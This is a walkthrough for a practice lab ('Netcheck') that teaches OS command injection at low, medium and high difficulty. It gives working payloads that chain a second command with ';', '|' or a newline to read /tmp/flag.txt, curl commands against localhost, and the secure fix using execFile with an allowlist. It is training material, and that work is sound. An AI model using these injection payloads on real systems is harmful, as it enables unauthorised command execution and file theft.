# Lab 16 — Basic OS Command Injection ("Netcheck") · Walkthrough

## 1. The idea (in plain words)
Some apps run **real system commands** to do their job — "ping this host", "look up that domain",
"convert this file". If they build that command by **gluing your input into a text string** and
handing it to a shell, you can add your own commands with **shell punctuation**.

Netcheck runs `nslookup <host>` where `<host>` is whatever you type. The shell treats characters like
`;`, `|`, and a newline as **"end of this command, start the next one."** So if you can smuggle one
in, you run *your* command on their server.

**Analogy:** it's SQL injection, but for the operating system's shell instead of a database. The flag
is sitting in a file at `/tmp/flag.txt`; make the server run `cat /tmp/flag.txt` and read the output.

## 2. Key technique
Break out of the intended `nslookup` command with a shell separator, then run `cat /tmp/flag.txt`.
The tool prints the **whole command's output**, so your `cat` shows up right there.

## 3. Setup
Sign in as **`demo` / `demo123`**. Type `127.0.0.1` and Check — you get raw `nslookup` output (the
resolver may not answer; that's fine, the command still runs). Read **`/robots.txt`** — it says the
tool shells out and points at `/tmp/flag.txt`.

**Encoding note:** shell characters must be percent-encoded in the URL so the query parser passes
them through literally — `;` is `%3B`, a newline is `%0A`, a space is `%20`. The web UI does this for
you (it `encodeURIComponent`s the field), so in the browser you can just type the raw payload.

## 4. LOW — chain a command with `;`
No filtering at all.

**Browser way:** in the *host* box type `127.0.0.1;cat /tmp/flag.txt` and Check.

**Terminal way:**
```bash
curl -s -c j -X POST localhost:3000/api/login -H 'content-type: application/json' \
  --data '{"username":"demo","password":"demo123"}'
# %3B = ';'   %20 = space
curl -s -b j 'localhost:3000/api/check?host=127.0.0.1%3Bcat%20/tmp/flag.txt'
```
**What happened:** the server ran `nslookup 127.0.0.1; cat /tmp/flag.txt`. The shell ran `nslookup`,
then your `cat` — whose output (the flag) came back in the response. **Lesson:** user input in a shell
string is code, not data.

## 5. MEDIUM — `;` and `&` are stripped, so use a pipe
Medium removes `;` and `&`, so a plain chain becomes junk arguments to `nslookup` (no flag). But it
forgot the **pipe** `|`. A pipe sends one command's output into the next — and `cat <file>` **ignores
its stdin and prints the file** regardless, so it still leaks the flag.

**Browser way:** *host* = `127.0.0.1|cat /tmp/flag.txt`, Check.

**Terminal way:**
```bash
# %7C = '|'
curl -s -b j 'localhost:3000/api/check?host=127.0.0.1%7Ccat%20/tmp/flag.txt'
```
**What happened:** `nslookup 127.0.0.1 | cat /tmp/flag.txt` — nslookup's output is piped into `cat`,
which ignores it and prints the flag file. **Lesson:** stripping a couple of characters is a
denylist; the shell has many separators.

## 6. HIGH — `;`, `&`, `|` stripped, so use a newline
High strips `;`, `&`, and `|`. But a shell also treats a **newline** as a command separator, and the
filter forgot it.

**Browser way:** *host* = type `127.0.0.1`, press **Shift+Enter** to add a line break (or paste a
value with a newline), then `cat /tmp/flag.txt`, and Check. (If the field won't hold a newline, use
the terminal.)

**Terminal way:**
```bash
# %0A = newline
curl -s -b j 'localhost:3000/api/check?host=127.0.0.1%0Acat%20/tmp/flag.txt'
```
**What happened:** the command string became two lines — `nslookup 127.0.0.1` then `cat
/tmp/flag.txt` — and the shell ran both. **Lesson:** you can't enumerate every dangerous character;
denylists always miss one.

## 7. IMPOSSIBLE — don't use a shell at all
The secure build calls `execFile('nslookup', [host])`: the program and its arguments are passed
**directly** (an argv array), with **no shell** in between. Now `;`, `|`, and newlines are just
characters in the hostname argument — `nslookup` tries to resolve the whole weird string and fails,
but nothing else runs.

**Lesson:** the fix for command injection is **not** escaping or blacklisting — it's **removing the
shell**. Use `execFile`/`spawn` with an argument array (or a library that never invokes a shell), and
if you must accept a hostname, validate it against a strict allowlist (letters, digits, dots,
hyphens).

## 8. Glossary
- **Shell metacharacters** — `;`, `|`, `&`, newline, `$()`, backticks: punctuation the shell
  interprets to chain, pipe, or substitute commands.
- **`child_process.exec` vs `execFile`** — `exec` runs a string through `/bin/sh -c` (injectable);
  `execFile` runs a program with an argv array and **no shell** (safe).
- **Command chaining** — running a second command after the first (`;`, newline) or alongside it
  (`|`, `&`).
- **Denylist vs allowlist** — removing known-bad characters always leaks; allow only known-good input
  and, better, never build a shell command from user input at all.
